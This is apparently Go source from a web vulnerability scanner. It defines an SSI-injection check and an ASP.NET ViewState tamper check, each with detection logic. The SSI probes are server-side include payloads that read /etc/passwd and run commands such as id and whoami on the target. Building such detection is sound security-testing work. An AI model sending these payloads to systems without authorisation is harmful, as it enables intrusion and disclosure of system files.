package activescan

import (
	"encoding/base64"
	"strconv"
	"strings"

	"github.com/vexar/vexar/internal/intruder"
	"github.com/vexar/vexar/internal/scanner"
)

// --- SSI injection ----------------------------------------------------------

var ssiCheck = Check{
	ID:        "ssi_injection",
	Title:     "SSI injection",
	VulnClass: "ssi-injection",
	Severity:  scanner.High,
	Contexts: []intruder.PayloadContext{
		intruder.CtxQuery, intruder.CtxForm, intruder.CtxJSON, intruder.CtxXML, intruder.CtxRaw,
	},
	Groups: []ProbeGroup{
		{Level: 1, Role: "ssi", Payloads: []string{
			`<!--#include file="/etc/passwd" -->`,
			`<!--#exec cmd="id" -->`,
			`<!--#printenv -->`,
		}},
		{Level: 2, Role: "ssi", Payloads: append(
			firstN(intruder.GetPresetWordlist("ssi_injection"), 8),
			`<!--#include virtual="/etc/passwd" -->`,
			`<!--#exec cmd="whoami" -->`,
		)},
	},
	Analyze: analyzeSSI,
}

var ssiMarkers = []struct {
	literal string
	conf    string
}{
	{"root:x:0:0:", "certain"},
	{"DOCUMENT_ROOT=", "firm"},
	{"SERVER_SOFTWARE=", "firm"},
}

func analyzeSSI(base *ProbeResult, defs []ProbeGroup, cfg Config, groups [][]*ProbeResult, pt InsertionPoint) *Analysis {
	if base == nil || base.Flow == nil {
		return nil
	}
	baseBody := bodyOf(base)
	for g, grp := range defs {
		if grp.Role != "ssi" || g >= len(groups) {
			continue
		}
		for i, r := range groups[g] {
			if r == nil || r.Err != "" || r.Flow == nil {
				continue
			}
			body := bodyOf(r)
			if m := cmdUIDRE.FindString(body); m != "" && !cmdUIDRE.MatchString(baseBody) {
				return &Analysis{Found: true, Confidence: "certain", Evidence: flatIndex(groups, g, i),
					Detail: "SSI directive executed at " + pt.Location + " parameter '" + pt.Name + "': probe " + strconv.Quote(r.Payload) + " produced marker " + strconv.Quote(m) + " (absent from baseline)."}
			}
			for _, m := range ssiMarkers {
				if strings.Contains(body, m.literal) && !strings.Contains(baseBody, m.literal) {
					return &Analysis{Found: true, Confidence: m.conf, Evidence: flatIndex(groups, g, i),
						Detail: "SSI directive executed at " + pt.Location + " parameter '" + pt.Name + "': probe " + strconv.Quote(r.Payload) + " produced marker " + strconv.Quote(m.literal) + " (absent from baseline)."}
				}
			}
		}
	}
	return nil
}

// --- ASP.NET ViewState without MAC ------------------------------------------

// viewStateCheck tampers the __VIEWSTATE field value (last byte flipped).
// ASP.NET with EnableViewStateMac appends a 20-byte HMAC; any flip is
// rejected. Acceptance of the tampered value (response similar to the
// clean baseline) proves the MAC is absent/unchecked.
var viewStateCheck = Check{
	ID:        "aspnet_viewstate",
	Title:     "ASP.NET ViewState without MAC enabled",
	VulnClass: "aspnet-viewstate-mac",
	Severity:  scanner.High,
	Contexts: []intruder.PayloadContext{
		intruder.CtxForm, intruder.CtxQuery, intruder.CtxRaw,
	},
	Groups: []ProbeGroup{
		{Level: 1, Role: "viewstate", Dynamic: tamperViewState},
	},
	Analyze: analyzeViewState,
}

// tamperViewState flips the last decoded byte and re-encodes. Returns nil
// when the base value is not plausible base64 ViewState material.
func tamperViewState(base string, _ Config) []string {
	raw, err := base64.StdEncoding.DecodeString(base)
	if err != nil || len(raw) < 24 {
		// Try raw-url / unpadded variants.
		raw, err = base64.RawURLEncoding.DecodeString(base)
		if err != nil || len(raw) < 24 {
			return nil
		}
		raw[len(raw)-1] ^= 0xFF
		return []string{base64.RawURLEncoding.EncodeToString(raw)}
	}
	raw[len(raw)-1] ^= 0xFF
	return []string{base64.StdEncoding.EncodeToString(raw)}
}

func analyzeViewState(base *ProbeResult, defs []ProbeGroup, cfg Config, groups [][]*ProbeResult, pt InsertionPoint) *Analysis {
	if !strings.Contains(strings.ToLower(pt.Name), "viewstate") {
		return nil
	}
	if base == nil || base.Flow == nil {
		return nil
	}
	for g, grp := range defs {
		if grp.Role != "viewstate" || g >= len(groups) {
			continue
		}
		for i, r := range groups[g] {
			if r == nil || r.Err != "" || r.Flow == nil {
				continue
			}
			// Accepted tamper: same outcome as the clean baseline post
			// (status equal and body similar). Rejection (MAC failure
			// error page / status change) is the safe behaviour.
			if statusOf(r) == statusOf(base) && similarMasked(base, r, base) {
				return &Analysis{Found: true, Confidence: "firm", Evidence: flatIndex(groups, g, i),
					Detail: "ASP.NET ViewState accepted with tampered MAC at " + pt.Location + " parameter '" + pt.Name + "': flipped-byte probe received the same response as the clean baseline, indicating EnableViewStateMac is off or unenforced."}
			}
		}
	}
	return nil
}
